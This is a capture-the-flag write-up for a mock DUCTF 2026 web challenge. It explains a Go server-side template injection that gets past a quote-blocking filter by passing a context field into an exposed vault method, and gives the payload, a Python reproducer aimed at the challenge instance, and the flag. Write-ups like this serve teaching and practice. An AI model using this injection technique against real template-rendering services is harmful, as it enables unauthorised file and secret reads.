===============================================================================
DUCTF 2026 Mock - Templar Writeup
Category: Web
Points: 500
Author: Hemal
===============================================================================

CHALLENGE DESCRIPTION:
----------------------
The Greeting Card Studio renders a user-supplied `tpl` parameter. Its WAF
rejects quotation marks and common template-injection keywords. The challenge
description hints that the desired path is already present in the template
context, so the solution should not need to write a file path as a string.

FILES PROVIDED:
---------------
- `desc.txt`

SOLUTION:
---------

1. IDENTIFY THE TEMPLATE ENGINE AND CONTEXT

   The default form value is `Hello {{.User}}, happy new year!`, which uses Go
   template syntax. Rendering `{{.}}` prints the card context, while probing
   exported fields reveals:

   - `{{.User}}` → `guest`
   - `{{.Host}}` → the container hostname
   - `{{.FlagFile}}` → `/dev/shm/p4rt14l_a7f29c3e.tpl`
   - `{{.Store}}` → a `main.Vault` object

2. FIND THE VAULT ACCESSOR

   Go templates can invoke exported methods. The probe `{{.Store.Get}}`
   produces `wrong number of args for Get: want 1 got 0`, confirming that the
   vault exposes a one-argument `Get` method. The pre-existing `.FlagFile`
   field can supply that argument without quotes or a literal secret path.

3. READ THE FLAG

   Send this quote-free payload as `tpl`:

   ```text
   {{.Store.Get .FlagFile}}
   ```

   A complete reproducer is:

   ```python
   import re
   import requests

   BASE = "https://templar-f11372abbe16.inst.mock.ductf.com/render"
   response = requests.get(
       BASE,
       params={"tpl": "{{.Store.Get .FlagFile}}"},
       timeout=15,
   )
   response.raise_for_status()

   flag = re.search(r"DUCTF\{[^}]+\}", response.text)
   assert flag, response.text
   print(flag.group(0))
   ```

   The vault resolves the provided path and returns the flag.

TOOLS USED:
-----------
- curl
- Python 3 with `requests`

FLAG:
-----
DUCTF{5tripPeD_boX_no_she1l_m3tH0D_C41l_f1le_Read}
